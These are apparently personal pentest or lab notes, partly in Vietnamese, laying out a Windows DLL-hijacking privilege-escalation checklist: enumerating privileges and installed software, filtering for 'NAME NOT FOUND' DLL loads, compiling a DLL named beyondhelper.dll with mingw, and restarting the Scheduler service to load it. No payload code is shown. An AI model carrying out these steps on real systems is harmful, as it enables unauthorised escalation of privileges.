 - [ ] `whoami /priv`
      SeShutdownPrivilege           Shut down the system                 Disabled
- [ ] Get-ItemProperty "HKLM:\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" | select displayname
- [ ] set filter như ảnh
![[Screenshot 2026-09-17 at 05.57.04.png]]

xem cái nào hiện NAME NOT FOUND nhiều nhất thì có khả năng chèn dll
![[Screenshot 2026-09-17 at 06.25.23.png]]

- [ ] `x86_64-w64-mingw32-gcc TextShaping.cpp --shared -o beyondhelper.dll`
- [ ] `sc.exe stop Scheduler`  
- [ ] `sc.exe start Scheduler`